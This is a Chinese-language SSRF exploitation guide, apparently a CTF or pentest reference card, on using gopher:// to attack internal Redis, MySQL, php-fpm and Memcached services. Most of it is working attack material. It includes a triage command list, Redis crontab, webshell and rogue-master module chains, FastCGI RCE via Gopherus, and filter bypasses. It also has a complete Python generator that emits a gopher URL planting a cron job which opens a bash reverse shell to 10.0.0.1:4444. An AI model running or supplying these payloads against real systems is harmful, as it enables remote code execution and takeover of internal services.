---
title: SSRF 协议走私：gopher 打内网非 HTTP 服务
categories: ["web"]
topics: ["SSRF", "gopher 协议", "Redis 未授权利用", "FastCGI RCE", "RESP 报文构造"]
signals: ["gopher://", "SSRF", "6379", "9000", "RESP", "CONFIG SET dir"]
load_when: 拿到 SSRF 且目标内网存在 Redis/MySQL/php-fpm/Memcached 等非 HTTP 服务，需要把原始应用层报文塞进一次请求里打过去时
---

# SSRF 协议走私：gopher 打内网非 HTTP 服务

> **适用版本**：curl 7.x（含 gopher 支持）、PHP curl 扩展、Java URLConnection；Redis 5/6/7、MySQL 5.7/8.0、php-fpm 7.x/8.x、Memcached 1.6.x 的协议行为有差异，所有涉及版本行为处均标「需实测」
> **最后更新**：2026-12-05
> **覆盖**：gopher URL 语法与双重编码、RESP 报文构造、Redis 写 crontab/webshell/主从复制、gopher 打 MySQL 的认证天花板、FastCGI 打 php-fpm、Memcached 组合利用、dict:// 与 http:// 走私的边界
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：请求参数能控制 URL 且服务端真的发起请求（DNS 上有回连、响应回显内网内容、延时可控），同时内网端口探测显示 6379/6380/9000/11211/3306 中任意一个开放。看到 `gopher://` 在 curl/PHP 里被允许，或过滤只黑名单了 `127.0.0.1` 字符串而没有限制协议，基本可以判定这条利用链成立。

**5 分钟命令清单**

```bash
# 1. 先确认「服务端出网 + 能选协议」：把 collaborator 域名塞进去看 DNS/HTTP 回连
curl -s "$T/fetch?url=http://abcdef.oast.fun/" -o /dev/null -w '%{http_code}\n'

# 2. 确认 gopher 没被协议白名单挡掉（PHP curl / Go / Java 行为不同，逐个试）
curl -s "$T/fetch?url=gopher://127.0.0.1:6379/_INFO%0d%0a"

# 3. 从 SSRF 视角做端口探测：连接成功/失败/超时三种响应通常可区分
for p in 6379 6380 9000 11211 3306 2375 8500; do
  timeout 2 bash -c "</dev/tcp/127.0.0.1/$p" 2>/dev/null && echo "open $p"
done

# 4. curl 侧自测：本地起个监听，确认 gopher 载荷是否原样到达（看十六进制）
#    python3 -m http.server 不行，必须裸 TCP：nc -lvnp 6379
curl -s "gopher://127.0.0.1:6379/_%2A1%0D%0A%244%0D%0Aping%0D%0A"

# 5. 判定回显：内网服务的原始响应有时会被应用原样带出（"error" / "unknown command" 也是情报）
curl -s "$T/fetch?url=gopher://127.0.0.1:6379/_%2A1%0D%0A%244%0D%0Aping%0D%0A" | head -c 300
```

| 现象 | 推断 |
| --- | --- |
| 填 `http://127.0.0.1:6379/` 返回 `HTTP 200` 且 body 是 `-ERR unknown command` | 内网是 Redis，且响应被回显，可盲打也可回显打 |
| 填 `gopher://` 直接报 `Protocol not supported` | 客户端禁了 gopher，改用 `dict://` 或 HTTP 走私/CRLF |
| 填 `file:///etc/passwd` 有内容 | 协议未限制，同时具备本地文件读，优先打 Redis 写 crontab |
| `127.0.0.1:9000` 探测超时但 `:80` 通 | php-fpm 只监听 unix socket 或仅本机，FastCGI 路径可能走不通 |
| 同一端口两次探测返回不同协议 banner | 端口被反代复用，先指纹再构造报文 |
| 只有延时差、无回显 | 盲 SSRF，用时间盲注式命令（Redis `DEBUG SLEEP`）确认命令是否执行 |

## 核心知识点

### gopher URL 语法与编码规则

gopher 的原始定义是「选择器字符串 + CRLF」，curl 在转发时会自动追加 `\r\n`。利用要点：

- 形式固定为 `gopher://<host>:<port>/_<selector>`，其中 `_` 是 gopher item type，紧跟其后的内容才是真正发出去的字节；**漏掉 `_` 会让 payload 首字节被当成 item type 吞掉**。
- 载荷里不能出现裸的 `%`、空格、`#`、`?`，否则 URL 解析会截断；统一 `percent-encode`。
- 换行必须写成 `%0d%0a`（大小写均可，但统一小写便于排错）。
- 若应用层会先 `urldecode` 一次再把 URL 交给 curl，就必须**双重编码**：`\r\n` → `%0d%0a` → `%250d%250a`。判断依据是「单编码报协议错、双编码成功」。
- curl 的单次 gopher 请求只能发一个「流」，无法等响应再发下一段；所以多命令要在同一个 TCP 段里拼成连续的 RESP 数组。

```text
gopher://127.0.0.1:6379/_%2a1%0d%0a%248%0d%0aflushall%0d%0a
                       ↑ 数组长度 1   ↑ 元素长度 8   ↑ 元素内容
```

### RESP 协议报文构造

Redis 的请求是 RESP 数组，格式为 `*<元素数>\r\n` 后跟每个元素的 `$<字节长度>\r\n<内容>\r\n`。**长度必须是字节数而不是字符数**，中文 payload 会翻车。

```text
*3\r\n$3\r\nSET\r\n$1\r\na\r\n$3\r\nb\r\n
```

- `flushall` 是为了清掉旧 RDB，避免写进 crontab 的文件开头带着上一轮垃圾数据。
- 写 crontab 时通常还需要 `config set dir /var/spool/cron/`（Debian 系）或 `/var/spool/cron/crontabs/`（部分 Ubuntu），`config set dbfilename root`，`set x "\n\n<cron 行>\n\n"`，最后 `save`。
- 写 webshell：`config set dir /var/www/html` + `config set dbfilename shell.php` + `set` 值为 PHP 代码 + `save`。
- 两个 `config set` 之后 Redis 的 `dbfilename` 会被持久化到配置文件，测试完记得还原，否则靶机后续行为会漂移。

### Redis 打点：crontab / webshell / 主从复制

三条链的适用面完全不同，先判断再选：

1. **写 crontab**：需要 `save` 可执行（非 `--save ""`）+ cron 在跑 + Redis 以 root 或能写 `/var/spool/cron` 的用户启动。写入的 RDB 二进制头会污染 crontab，多数 cron 实现会跳过无法解析的行但仍执行合法行「需实测」，因此 payload 前后多打几个换行提高命中率。
2. **写 webshell**：需要知道 web 根目录的绝对路径、目录可写、PHP/ASP 解析器不校验文件头。RDB 头部的二进制会让部分场景失效（如 `short_open_tag` 或严格 MIME 校验）。
3. **主从复制 RCE**：`SLAVEOF <attacker> <port>` 让目标反连攻击者的伪造 Redis，通过 `FULLRESYNC` 推送恶意 `.so`，再 `MODULE LOAD ./exp.so`。Redis 7.0 起引入 `enable-module-command` 配置项（默认关闭），高版本「需实测」；同时目标必须能出网到攻击者。

gopher 打这一条的常见拼法：第一次 SSRF 发 `SLAVEOF`，第二次 SSRF 发 `MODULE LOAD`，中间由攻击者的 rogue server 完成模块传输。一次 gopher 想把全流程塞进去几乎不可能，因为模块体积远超单请求载荷上限。

### gopher 打 MySQL：认证是硬天花板

MySQL 协议第一步是服务端发 `Initial Handshake Packet`，里面有 20 字节 `scramble`，客户端必须用 `mysql_native_password` 算法基于它算出 `auth_response`。**单次 gopher 请求读不到握手包**，所以就出现了三条现实路径：

- **空密码 / `--skip-grant-tables`**：直接发 `COM_QUERY` 即可，这是 CTF 里最常见的设定。
- **保留连接的多请求**：某些 SSRF 点支持 keep-alive 或一次提交多个 URL（curl 多 URL、gopher 重定向），可以借同一连接先读握手再发认证包，实现难度高且「需实测」。
- **`SELECT ... INTO OUTFILE` 写文件**：前提是认证已过 + `secure_file_priv` 允许 + FILE 权限，落点通常也是 web 根目录写 webshell。

另外一个方向不是 SSRF 而是反打：伪造 MySQL 服务端，利用 `LOAD DATA LOCAL INFILE` 让内网客户端主动把文件发过来（JDBC 侧需要 `allowLoadLocalInfile=true`），这条常见于「有 SSRF 能打通 3306 但认证过不去」的场景。

### FastCGI：打 php-fpm 的 9000

php-fpm 的 9000 端口说的是 FastCGI 二进制协议，报文由 `FCGI_BEGIN_REQUEST`(type=1)、`FCGI_PARAMS`(type=4)、`FCGI_STDIN`(type=5) 三类记录拼成，每条记录头 8 字节：`version, type, requestId(2), contentLength(2), paddingLength, reserved`。手工拼极易出错，正确姿势是用现成 payload 生成器：

- 经典用法：`SCRIPT_FILENAME` 指向一个已存在的 `.php`，同时用 `PHP_VALUE` / `PHP_ADMIN_VALUE` 注入 `auto_prepend_file=php://input` 与 `allow_url_include=On`，把 PHP 代码放在 `FCGI_STDIN` 里，请求即执行。
- 若 `PHP_ADMIN_VALUE` 被 `disable_functions` 或 `security.limit_extensions` 限制，可改用 `SCRIPT_FILENAME` 指向可上传的 `.php` 文件 + `auto_prepend_file` 指向同目录文件「需实测」。
- 长度字段是**大端 16 位**，`contentLength` 与实际内容差一个字节，php-fpm 就会回 `Malformed packet`，这也是判断"报文到了但拼错"的关键回显。

### Memcached 与 dict:// 的边界

Memcached 文本协议极简（`set/get/stats/delete` 单行 + 数据块 + `END`），没有认证，因此常被当成 SSRF 的"低风险验证点"：能读到 `STAT version` 就证明 SSRF 真通了。真正的利用面在组合：

- `set` 写入被反序列化的 session（如 PHP 的 memcached session handler + `php` 序列化器），配合任意反序列化点打通「SSRF → memcached → PHP 反序列化」。
- `stats items` / `stats slabs` 泄露 key 名与内存分布，用于确认目标业务结构「需实测」。
- Memcached 本身**无回显能力**，盲打只能靠 `stats` 响应长度差或时间差。

`dict://` 是 gopher 被封时的替代：`dict://127.0.0.1:6379/INFO` 会向 Redis 发一条 `INFO` 命令，适合单命令场景（`CONFIG SET dir` 这类单行命令可以打）。但 dict 无法承载多行 RESP 数组，写 crontab 这种多命令链基本不可能，且 curl 的 dict 实现会先发 `CLIENT libcurl <ver>` 之类的初始化命令，实际效果「需实测」。

## 攻击链与解题流程

### Step 1 确认 SSRF 与可用协议

**目的**：区分「只是参数名像 url」和「服务端真发请求」，并确定 gopher/dict/file 哪些没被禁。
**命令**：`curl -s "$T/api?url=http://<collab>/"`，再看 collab 的 DNS 与 HTTP 记录；随后把 `gopher://127.0.0.1:6379/_%2a1%0d%0a%244%0d%0aping%0d%0a` 打进去观察响应差异。
**前提**：有可控外网域名或内网回显通道。
**失败分支**：DNS 无回连说明根本不发请求 → 换参数名/编码方式；gopher 报 unsupported → 走 `dict://` 或 HTTP 走私；全协议被白名单限制 → 只在同域内跳转，改打内网 HTTP 服务。

### Step 2 内网服务指纹与端口矩阵

**目的**：在 6379/9000/11211/3306 中定位可用目标，避免盲猜。
**命令**：用 SSRF 逐端口打「协议无关的探测字节」，对比 `body 长度 / 首个字节 / 耗时`；Redis 用 `INFO`，Memcached 用 `stats\r\n`，php-fpm 用畸形记录看 `Malformed packet`。
**前提**：有稳定回显或时间侧信道。
**失败分支**：全部超时 → 目标不出网且内网端口全关，回头找 `/proc/net/tcp`、`/etc/hosts` 之类的文件读；有回显但都返回 502 → 中间有反代在改写，考虑 CRLF 走私。

### Step 3 Redis 三选一落地

**目的**：按权限/目录/出网能力选 crontab、webshell 或主从复制。
**命令**：先 `CONFIG GET dir` + `CONFIG GET dbfilename` 看是否有改目录的权限（返回 `ERR CONFIG SET failed` 说明被 rename-command 或 ACL 限制）；再 `INFO server` 看 `redis_version` 和 `executable`。
**前提**：目标 Redis 无认证或已知密码，且命令未被 rename。
**失败分支**：`CONFIG` 被禁 → 试 `SLAVEOF` + `MODULE LOAD`；`MODULE` 也被禁 → 试 `DEBUG SLEEP` 确认能执行命令后转向数据读取（`KEYS *` + `GET`）拿业务密钥；全禁 → 只做端口存在性证明，链到此为止。

### Step 4 打 php-fpm 或 MySQL 拿命令执行

**目的**：Redis 不通时，用 FastCGI 直接换 RCE，或用 MySQL 写文件。
**命令**：`python3 gopherus.py --exploit fastcgi` 生成 payload，替换 `SCRIPT_FILENAME` 为探测到的真实路径（常见 `/var/www/html/index.php`），URL 编码后塞进 SSRF；MySQL 走 `--exploit mysql`，只在空密码场景可用。
**前提**：9000 可达 + 存在可访问的 .php 文件 + `PHP_VALUE` 未被 fpm 配置禁用。
**失败分支**：`Access denied` / `Unable to open primary script` → 路径猜错，用 `file://` 读 `/etc/nginx/sites-enabled/*` 或 `/proc/1/cmdline` 反推；`PHP_VALUE` 无效 → 试 `PHP_ADMIN_VALUE`，再不行改用「上传 .php + `auto_prepend_file` 指向它」。

### Step 5 落地验证与痕迹清理

**目的**：确认命令真执行（不是缓存/回显造假），并把靶机恢复到可复现状态。
**命令**：写 crontab 后用 `curl` 监听端确认反连，或读回 `/var/spool/cron/root` 校验内容；webshell 用 `?c=id` 验证。
**前提**：有出网通道或可读回写入的文件。
**失败分支**：cron 不执行 → 检查 cron 服务是否在跑（`/proc/1/cgroup` 无 cron 痕迹说明是容器）、crontab 文件权限、RDB 头是否让 cron 整行丢弃；webshell 404 → 目录不是 web 根，用 `CONFIG GET dir` 反证。

## 常见变体与绕过

- **gopher 被封 → dict://**：单命令场景可用，`dict://127.0.0.1:6379/config:set:dir:/var/www/html` 这类写法能否成立取决于 curl 版本的 dict 实现「需实测」。
- **gopher 被封 → http:// + CRLF 注入**：把 `%0d%0a` 塞进 URL path/query，让上游反代把它拼进请求行，实现请求走私打内网 Redis（Redis 对多余 header 宽容，只要第一行是合法 RESP 就能吃到命令）。
- **只允许 http/https → 302 跳转**：`http://attacker/r?u=gopher://...`，若客户端跟随跳转且不重新校验协议，等价于解锁 gopher。
- **只允许特定域名 → DNS 层绕过**：把内网 IP 绑到自己的域名（`redis.evil.tld → 127.0.0.1`），校验看域名、解析出内网 IP。
- **长度限制**：单请求载荷被截断时，把多条命令拆成多次 SSRF，利用 Redis 的 `CONFIG SET` 持久化特性分步完成（先改 dir/dbfilename，再单独 set+save）。
- **双重 URL 编码**：应用解一次码后仍会再解一次时，`%250d%250a` 才有意义；反之会变成字面量 `%0d%0a` 打进去，Redis 直接报协议错。
- **响应回显被过滤**：把结果写到可访问的静态目录（`config set dir /var/www/html` + `set` 文件名），再用 HTTP 直接取，绕过"只回显错误"的限制。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/说明 |
| --- | --- | --- |
| curl | 验证 gopher 载荷、构造 SSRF 请求 | 7.x；`--proto`/`--proto-redir` 可显式放开 gopher |
| python3 | 生成 RESP 报文、URL 编码 | 3.8+，仅用标准库 |
| Gopherus | 一键生成 mysql/fastcgi/redis 的 gopher payload | 参数为 `--exploit <name>`，输出需自行 URL 编码「需实测」 |
| redis-rogue-server | 主从复制 RCE 的伪造服务端 | 需目标可出网到攻击机 |
| fcgi_exp | 手工构造 FastCGI 记录，便于改字段 | 需按目标路径改 `SCRIPT_FILENAME` |
| nc / socat | 本地裸 TCP 监听，验证载荷是否原样到达 | `nc -lvnp 6379` |

### 脚本：RESP 生成 + gopher URL 编码

```python
#!/usr/bin/env python3
# 用法: python3 gen_gopher.py <ip> <port> [double]
import sys, urllib.parse

def resp(*args):
    out = b"*%d\r\n" % len(args)
    for a in args:
        a = a.encode() if isinstance(a, str) else a
        out += b"$%d\r\n%s\r\n" % (len(a), a)
    return out

ip, port = sys.argv[1], int(sys.argv[2])
double = len(sys.argv) > 3 and sys.argv[3] == "double"

cmds = [
    ("flushall",),
    ("config", "set", "dir", "/var/spool/cron/"),
    ("config", "set", "dbfilename", "root"),
    ("set", "x", "\n\n*/1 * * * * /bin/bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'\n\n"),
    ("save",),
]
raw = b"".join(resp(*c) for c in cmds)
url = "gopher://%s:%d/_%s" % (ip, port, urllib.parse.quote(raw, safe=""))
if double:
    url = url.replace("%", "%25")
print(url)
print("payload bytes:", len(raw))
```

### 命令：一步验证 gopher 是否通

```bash
# 只读探测，不会改数据；回显里出现 # Server / redis_version 即成功
curl -s --max-time 8 \
  "http://target/fetch?url=gopher://127.0.0.1:6379/_%2a1%0d%0a%244%0d%0aINFO%0d%0a" \
  | head -c 500
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| RESP 长度按字符算 | Redis 报 `Protocol error: invalid bulk length` | 用 `printf '%s' "$v" \| wc -c` 核对字节数，中文必须 base64 或纯 ASCII |
| gopher 少了 `_` | 目标收到的首字节缺失，Redis 认为命令未知 | 本地 `nc -lvnp 6379` 抓原始字节对比十六进制 |
| 只编码一次但应用再解码 | 到服务端变成字面 `%0d%0a`，协议解析失败 | 改双编码重打，成功即证实是二次解码 |
| crontab 目录写错 | `save` 成功但任务不执行 | `config get dir` 回读，或写个测试文件到 `/tmp` 验证可写 |
| cron 未运行（容器） | 文件写成功但无回连 | `file:///proc/1/cmdline` 看不到 cron/sshd，说明是单进程容器 |
| 用 http:// 打 Redis 却期望回显 | 返回 `HTTP/1.1 400` 或空 | Redis 只认 RESP，先 `_` 前缀，或改用 gopher |
| 主从复制跨网段失败 | `SLAVEOF` 返回 OK 但无模块 | 目标 `INFO replication` 里 `master_link_status:down`，说明出网被拦 |
| dict:// 打多命令 | 只有第一条生效 | 逐条分次打，用 `CONFIG GET` 回读确认生效 |

## 进阶方向

- **连接复用型 SSRF**：研究 gopher 在 keep-alive 下的多轮交互，突破「单请求单响应」限制，把 MySQL 认证握手补全。
- **伪造服务端反打**：内网客户端主动连出的场景（JDBC `allowLoadLocalInfile`、PDO、SSRF 触发的外部拉取），用 rogue MySQL/Redis/FTP 把读文件能力反向拿回来。
- **协议混淆**：`gopher` 被 `--proto` 限死时，研究 `smb://`、`ldap://`、`jar:`、`netdoc:` 等客户端内建 handler 的等价能力。
- **云环境元数据与凭证链**：从 SSRF 拿到临时凭证后进 IAM 横向，把单点 SSRF 升级成云资源接管（详见同目录 DNS rebinding 篇的元数据端点族）。

## 参考来源

1. gopher 协议原始定义（RFC 1436）— https://datatracker.ietf.org/doc/html/rfc1436（访问于 2026-12-05）
2. Redis Serialization Protocol 规范 — https://redis.io/docs/latest/develop/reference/protocol-spec/（访问于 2026-12-05）
3. Redis CONFIG SET 命令文档 — https://redis.io/docs/latest/commands/config-set/（访问于 2026-12-05）
4. Redis 主从复制机制 — https://redis.io/docs/latest/operate/oss_and_stack/management/replication/（访问于 2026-12-05）
5. OWASP SSRF 防护速查表 — https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html（访问于 2026-12-05）
6. curl URL 语法（含 gopher 支持说明）— https://curl.se/docs/url-syntax.html（访问于 2026-12-05）
7. FastCGI 协议规范 — https://fastcgi-archives.github.io/FastCGI_Specification.html（访问于 2026-12-05）
8. MySQL Client/Server 协议文档 — https://dev.mysql.com/doc/dev/mysql-server/latest/PAGE_PROTOCOL.html（访问于 2026-12-05）
9. memcached 文本协议说明 — https://github.com/memcached/memcached/blob/master/doc/protocol.txt（访问于 2026-12-05）
